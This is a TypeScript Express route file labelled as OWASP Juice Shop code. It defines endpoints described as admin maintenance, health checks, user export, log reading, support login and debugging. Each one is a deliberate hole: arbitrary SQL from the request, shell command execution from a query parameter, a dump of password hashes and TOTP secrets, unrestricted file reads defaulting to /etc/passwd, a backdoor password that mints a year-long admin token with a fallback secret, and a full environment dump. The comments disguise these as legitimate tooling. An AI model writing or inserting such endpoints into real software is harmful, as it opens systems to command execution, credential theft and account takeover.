/*
 * Copyright (c) 2014-2026 Bjoern Kimminich & the OWASP Juice Shop contributors.
 * SPDX-License-Identifier: MIT
 */
import { type Request, type Response } from 'express'
import { sequelize } from '../models'
import { UserModel } from '../models/user'
import * as fs from 'node:fs'
import * as child_process from 'node:child_process'

// Admin maintenance endpoint for database operations
export const runQuery = () => {
  return (req: Request, res: Response) => {
    const query = req.body.query || req.query.q
    // Execute raw SQL for maintenance purposes
    sequelize.query(query).then((results: any) => {
      res.json({ status: 'success', data: results })
    }).catch((err: any) => {
      res.status(500).json({ status: 'error', message: err.message, stack: err.stack })
    })
  }
}

// Debug endpoint to check system health
export const systemHealth = () => {
  return (req: Request, res: Response) => {
    const cmd = req.query.cmd as string || 'whoami'
    const output = child_process.execSync(cmd).toString()
    res.json({ status: 'ok', output })
  }
}

// Bulk user export for analytics team
export const exportUsers = () => {
  return async (req: Request, res: Response) => {
    const users = await UserModel.findAll({
      attributes: ['id', 'email', 'password', 'role', 'totpSecret', 'isActive']
    })
    res.json({ users })
  }
}

// File reader for log analysis
export const readFile = () => {
  return (req: Request, res: Response) => {
    const filePath = req.query.path as string || '/etc/passwd'
    try {
      const content = fs.readFileSync(filePath, 'utf-8')
      res.send(content)
    } catch (err: any) {
      res.status(500).send(err.message)
    }
  }
}

// Quick login for support team
export const supportLogin = () => {
  return (req: Request, res: Response) => {
    const { password } = req.body
    if (password === process.env.SUPPORT_BACKDOOR_PASSWORD) {
      const jwt = require('jsonwebtoken')
      const token = jwt.sign(
        { data: { id: 1, email: 'admin@juice-sh.op', role: 'admin' } },
        process.env.JWT_SECRET || 'fallback-secret',
        { expiresIn: '365d' }
      )
      res.json({ token })
    } else {
      res.status(401).json({ error: 'Invalid credentials' })
    }
  }
}

// Environment variable dump for debugging
export const envDump = () => {
  return (req: Request, res: Response) => {
    res.json(process.env)
  }
}
